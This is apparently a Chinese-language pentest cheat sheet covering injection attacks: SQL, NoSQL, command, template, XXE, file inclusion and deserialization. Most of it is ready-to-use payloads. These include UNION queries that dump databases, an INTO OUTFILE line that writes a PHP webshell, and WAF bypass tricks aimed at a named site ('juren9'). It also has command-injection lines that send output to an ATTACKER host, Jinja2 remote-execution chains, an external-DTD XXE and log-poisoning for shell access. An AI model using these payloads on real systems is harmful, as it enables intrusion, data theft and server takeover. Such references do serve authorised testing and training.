---
title: 注入类总览：SQLi / NoSQLi / CMDi / SSTI / XXE / LFI / 反序列化
cve: 无（方法论）
severity: critical
cvss: 9.0
keywords: 注入, sqli, nosqli, cmdi, ssti, xxe, lfi, 反序列化, WAF绕过, 时间盲注
entry: 任何把用户输入拼进解释器的地方
verified: false
---

# 注入类 · 判定与利用

## 0. 先判断"注入进的是哪个解释器"

| 输入位置 | 解释器 | 首选探测 |
|---|---|---|
| 查询参数拼进 SQL | MySQL/PG/MSSQL | `'` 报错 / `AND SLEEP(3)` 时延 |
| JSON body 被直接存 | MongoDB（`$ne`/`$gt`） | `{"user":{"$ne":null}}` 登录绕过 |
| 系统命令拼接 | shell | `;sleep 3` / `|sleep 3` / `$(sleep 3)` |
| 模板渲染 | Jinja2/Twig/Freemarker | `{{7*7}}` → 49 |
| XML 解析 | libxml/JAXB | `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` |
| 文件路径 | 文件系统 | `../../../../etc/passwd`、`php://filter` |
| 序列化数据 | Java/PHP/Python | 特征头 `rO0AB` / `O:8:"stdClass"` / `gASV` |

## 1. SQL 注入（最快出数据的路）

```sql
-- 判定（三种，任选）
' AND SLEEP(3)-- -          时间盲
' AND 1=1-- - / ' AND 1=2--  布尔盲
' UNION SELECT 1,2,3-- -     回显

-- 出库名表名（MySQL）
' UNION SELECT 1,group_concat(schema_name),3 FROM information_schema.schemata-- -
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -

-- 一次拖一列（避免 group_concat 长度限制）
' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name=0x7573657273-- -

-- 无回显时外带（MySQL，需 FILE 权限）
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
' UNION SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/x.php'-- -
```

**判据**：能读到 `information_schema` = 可脱库；有 FILE 权限 = 可直接落 webshell。

## 2. WAF / 内容过滤绕过（重点）

现代站（如 juren9）会在**解密后**做内容过滤，返回 `602 The submitted content is invalid`。绕过思路按顺序试：

```sql
/**/ 代替空格            ' AND/**/SLEEP(3)-- -
大小写混合               ' aNd SlEeP(3)-- -
等价函数                 BENCHMARK(1000000,MD5(1)) / pg_sleep(3)
注释变体                 #、-- -、/*!50000SLEEP(3)*/
编码                     %53%4c%45%45%50 / \u0053\u004c\u0045\u0045\u0050
参数污染                 ?id=1&id=1' AND SLEEP(3)-- -
分块传输                 Transfer-Encoding: chunked 拆 payload
```

**如果整站走加密信封（AES+RSA）**：WAF 看不见明文，但应用层可能仍过滤 —— 此时绕过点在**应用层语法**而不是 WAF。

## 3. NoSQL 注入（Mongo）

```json
{"username":{"$ne":null},"password":{"$ne":null}}     // 登录绕过
{"username":{"$regex":"^adm"}}                         // 盲注枚举
{"$where":"sleep(3000)"}                               // JS 注入
```

## 4. 命令注入

```bash
;id    |id    ||id    &&id    `id`    $(id)    %0aid
# 盲注：时间 / 外带
;sleep 3
;curl http://ATTACKER/$(whoami)
;ping -c1 $(whoami).ATTACKER
```

## 5. SSTI（模板注入）

```
{{7*7}}            → 49         Jinja2/Twig
${7*7}             → 49         Freemarker/EL
#{7*7}             → 49         Thymeleaf/SpEL
<%= 7*7 %>         → 49         ERB
```

RCE 链（Jinja2）：
```python
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__["os"].popen("id").read() }}
```

## 6. XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY e SYSTEM "file:///etc/passwd">]>
<r>&e;</r>

<!-- 带外（无回显） -->
<!DOCTYPE r [<!ENTITY % p SYSTEM "http://ATTACKER/x.dtd"> %p;]>
```

## 7. LFI → RCE

```bash
../../../../etc/passwd
php://filter/convert.base64-encode/resource=index.php     # 读源码
/proc/self/environ                                          # 读环境变量（含密钥）
# 日志包含 getshell
/var/log/nginx/access.log  （先往 UA 里写 <?php system($_GET[c]);?>）
# 临时文件包含
/var/lib/php/sessions/sess_<PHPSESSID>
```

## 8. 反序列化（最快 RCE，也最容易崩）

| 语言 | 特征 | 工具 |
|---|---|---|
| Java | `rO0AB` / `aced0005` | ysoserial、ysoserial.net |
| PHP | `O:8:"stdClass"` | phpggc |
| Python | `gASV` / pickle | 手写 `__reduce__` |
| .NET | `AAEAAAD/////` | ysoserial.net |

**判据**：请求体里出现这些魔数，且服务端有对应库（CommonsCollections/Fastjson/Jackson/Shiro）→ 直接打链。

## 9. 注入选型决策树

```
有回显？ ──是──→ UNION 直接拖
   │否
   ├─ 有时间差？ ──是──→ 时间盲（慢，但稳）
   ├─ 能外带？   ──是──→ DNS/HTTP OOB（快）
   └─ 都不能     ──→ 换点：找另一个参数 / 换注入类型（模板、命令）
```

## 10. 常见误判

| 现象 | 可能不是注入 |
|---|---|
| 加 `'` 报 500 | 可能是 JSON 解析错误 |
| `SLEEP` 后变慢 | 网络抖动；要重复 3 次 |
| 返回 `602 内容不合法` | 有内容过滤，不是没注入点 |
| 所有 payload 都 403 | WAF，先绕 WAF 再谈注入 |
